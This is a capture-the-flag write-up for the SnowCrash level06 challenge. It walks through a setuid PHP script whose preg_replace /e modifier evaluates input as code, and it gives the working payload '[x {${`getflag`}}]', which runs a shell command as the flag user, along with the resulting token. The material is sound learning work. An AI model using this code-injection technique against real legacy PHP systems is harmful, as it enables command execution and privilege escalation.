# Level06

```c
ls -la
total 24
dr-xr-x---+ 1 level06 level06  140 Mar  5  2016 .
d--x--x--x  1 root    users    340 Aug 30  2015 ..
-r-x------  1 level06 level06  220 Apr  3  2012 .bash_logout
-r-x------  1 level06 level06 3518 Aug 30  2015 .bashrc
-rwsr-x---+ 1 flag06  level06 7503 Aug 30  2015 level06
-rwxr-x---  1 flag06  level06  356 Mar  5  2016 level06.php
-r-x------  1 level06 level06  675 Apr  3  2012 .profile
```
There are a binary and a '.php' file set with SUID. We try to execute the binary
```
./level06
PHP Warning:  file_get_contents(): Filename cannot be empty in /home/user/level06/level06.php on line 4
```
The programs wait a file, we take a look inside the code:
```
cat level06.php 
#!/usr/bin/php
<?php
function y($m) { $m = preg_replace("/\./", " x ", $m); $m = preg_replace("/@/", " y", $m); return $m; }
function x($y, $z) { $a = file_get_contents($y); $a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a); $a = preg_replace("/\[/", "(", $a); $a = preg_replace("/\]/", ")", $a); return $a; }
$r = x($argv[1], $argv[2]); print $r;
?>
```
Let's analyze the code:
* ```$r = x($argv[1], $argv[2]); print $r;```\
  *The variable store the value of the return of fonction x before printing it.*
* ```function x($y, $z)```\
  *Takes to arguments (here is 2 command line arguments).*
* ```$a = file_get_contents($y);```\
  *a stores the content of the file, so the First argument must be a file.*
* ```$a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a);```\
  *The preg_replace function searches subject for matches to pattern and replaces them with replacement. Here it search for the pattern ```[x ... ]``` and the modifier '/e' is set. It calls the functin y() with whats between '[x' and ']'`.*
* ```$a = preg_replace("/\[/", "(", $a); $a = preg_replace("/\]/", ")", $a);```\
  *Replaces others '[' by '(' and ']' by ')'.*
* ```function y($m) { $m = preg_replace("/\./", " x ", $m); $m = preg_replace("/@/", " y", $m); return $m; }```\
  *This function takes an argument and replace '.' by 'x' and '@' by 'y'.* 

The vulnerability in this code is the '/e' modifier.\
If this modifier is set, preg_replace() does normal substitution of backreferences in the replacement string, **evaluates it as PHP code**, and uses the result for replacing the search string. Single quotes, double quotes, backslashes (\) and NULL chars will be escaped by backslashes in substituted backreferences. *([source](https://wiki.php.net/rfc/remove_preg_replace_eval_modifier)*)

So we know that if we got ```[x something]```, the code will evaluate ```something``` as a PHP code.
So we try this:
```
echo '[x `getflag`]' > /tmp/flag06
level06@SnowCrash:~$ ./level06 /tmp/flag06
`getflag`
```
It doesn't work because it consider 'getflag' as a text.
We need to interpreted it.\
If a dollar sign (\$) is encountered, the characters that follow it which can be used in a variable name will be interpreted as such and substituted. Use the \$ character to identify a string literal as an interpolated string. An interpolated string is a string literal that might contain interpolation expressions. When you resolve an interpolated string to a result string, the compiler replaces items with interpolation expressions by the string representations of the expression results. We need to use the {${}} format in PHP. ([source](https://www.php.net/manual/en/language.types.string.php#language.types.string.parsing.advanced))
```
echo '[x {${`getflag`}}]' > /tmp/flag06
level06@SnowCrash:~$ ./level06 /tmp/flag06
PHP Notice:  Undefined variable: Check flag.Here is your token : wiok45aaoguiboiki2tuin6ub
 in /home/user/level06/level06.php(4) : regexp code on line 1

```